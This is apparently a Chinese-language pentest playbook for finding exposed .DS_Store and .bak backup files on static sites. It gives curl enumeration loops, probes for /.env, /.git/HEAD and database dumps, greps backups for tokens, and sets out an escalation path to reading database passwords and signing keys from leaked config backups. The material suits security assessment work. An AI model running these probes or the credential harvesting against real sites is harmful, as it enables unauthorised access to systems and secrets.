# 静态站点 .DS_Store + *.bak 备份文件泄露

## 一句话原理
静态站点的 web 根就是开发者本地工程目录的镜像。用 Finder 浏览过该目录（macOS 会写 `.DS_Store`），
以及手工 `cp index.html index.html.bak` 之类留下的备份，如果整目录 rsync/scp 上线，
这些文件会被 nginx/CDN 原样当作静态资源对外提供 —— 零认证即可下载。

## 前置条件
1. 目标是纯静态托管（nginx / Apache / 各类 CDN 静态加速），路径直接映射 web 根；
2. 无需任何 Cookie / Token / 账号；
3. 执行端能直连目标（本机有系统代理时必须 `--noproxy '*'`，否则拿到代理页会造出假 200/假 404）。

## 侦察步骤（按顺序，全程只读 GET/HEAD）

### 0) 基线校准（必做）
```bash
H=<target-host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
     "https://$H/__nope_$(date +%s).txt"
```
记下"不存在"的默认响应：本族 nginx 常见 `404 555`。此后凡尺寸等于基线的一律判不存在。

### 1) .DS_Store 探测
```bash
for d in "" js/ css/ image/ images/ img/ static/ assets/ upload/; do
  printf '%-12s ' "/${d}.DS_Store"
  curl -sk --noproxy '*' -A "$UA" -o "/tmp/ds_$(echo "${d:-root}" | tr '/' '_').bin" \
       -w '%{http_code} %{size_download} %{content_type}\n' "https://$H/${d}.DS_Store"
done
```
成立判据（三条同时）：
- `200`；
- `Content-Type: application/octet-stream`（部分 server 给 `application/octet-stream; charset=utf-8`）；
- `Content-Length` 落在 macOS DS_Store 的分块档位：6148 / 8196 / 10244 / 12292 / 16388 …
- 二进制头 `xxd -l 16 file.bin` → `00 00 00 01 42 75 64 31`（"Bud1"）。

### 2) 解析 .DS_Store
```bash
strings -a -e b /tmp/ds_image_.bin       # 关键：-e b = UTF-16BE，macOS 存的是 UTF-16BE
strings -a /tmp/ds_image_.bin | grep -iE 'Users|Desktop|Volumes'   # ASCII 兜底
```
能取出两类东西：
- 开发者本地绝对路径，形如 `System/Volumes/Data/Users/<dev>/Desktop/<proj>/image/`；
- 该目录下的**真实文件与子目录名清单**（Finder 记录所有条目的名字）。

### 3) *.bak / 临时文件探测
候选应由第 2 步得到的文件名清单生成，而不是纯盲爆：
```bash
for p in index.html.bak index.htm.bak index.php.bak main.js.bak app.js.bak \
         style.css.bak index.html.old index.html~ .index.html.swp; do
  printf '%-20s ' "$p"
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "https://$H/$p"
done
curl -skI --noproxy '*' -A "$UA" "https://$H/index.html.bak"   # 看 Last-Modified
```
判据：`200` + `Content-Type: application/octet-stream` + 存在 `Last-Modified`；
再与线上同名文件比 size / sha256，**不同**即证明是历史版本，而不是 server 把请求回落到了首页。

### 4) 正文情报收割
```bash
curl -sk --noproxy '*' "https://$H/js/download.js.bak" | grep -oE 'https?://[^"'"'"' ]+'
curl -sk --noproxy '*' "https://$H/index.html.bak" | grep -iE 't\.me|telegram|api|token|@' | head -30
```
典型可得：旧分发域名、旧 App 落地页、旧 Telegram/客服账号、旧后端 API host、内联注释掉的调试开关。

## 阴性对照（证明不是"什么文件都能读"）
```bash
for p in /.git/HEAD /.env /www.zip /backup.zip /config.php /db.sql; do
  printf '%-16s ' "$p"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "https://$H$p"
done
```
全部落到 404 基线 → 说明只有站点自带的备份/DS_Store 泄露，不是版本库或配置包泄露，
定级按 info-expose / low 处理，别写成源码库失陷。

## 常见失败原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 任意路径都 200 | CDN 自定义错误页 / SPA fallback | 用第 0 步体积基线做差分；对比 body hash |
| 全部 404 但站确实有备份 | server 有 `location ~* \.(bak\|old)$ { deny all; }` | 试 `.BAK`/`.bak1`/`%2ebak`，命中率低，别死磕 |
| 子目录都没 .DS_Store | 图片/JS 走独立对象存储（OSS/S3） | 只在源站 web 根目录试 |
| 拿到代理错误页 | 本机系统代理未绕开 | 一律 `--noproxy '*'` |
| .bak 内容与线上一致 | 备份是上线后立刻留的 | 看 Last-Modified 与 diff，一致就价值有限 |

## 升级路径（low → 更高）
1. `.DS_Store` 的真实目录清单 → 直接去试未公开的 `/admin`、`/upload`、`/backup` 等目录；
2. 开发者本地路径 `/Users/<dev>/Desktop/<proj>/` → 判断是"个人手工部署"，可在 GitHub/搜索引擎关联该路径找同源工程；
3. `.bak` 中的旧域名 / 旧 Telegram / 旧 API host → 同运营方把同一模板铺多域，用于扩面测绘；
4. **若命中后端源码备份**（`.php.bak` / `.jsp.bak` / `.env.bak` / `config.php~`）→ 直接读数据库口令、签名密钥，
   这是本类漏洞从 info-leak 升级到后台接管 / 数据库访问的最常见跳板；
5. `.bak` 里的旧版 HTML 常保留已被线上删掉的接口调用与硬编码 token，配合前端逆向可继续挖未授权面。

## 定级说明
本次实例（静态站点、只泄露远端旧页面与本地开发路径）定 **low**：无凭据泄露、无可写面、无 RCE 路径。
只有升级到第 4 条（后端源码/配置备份）时才应提到 high。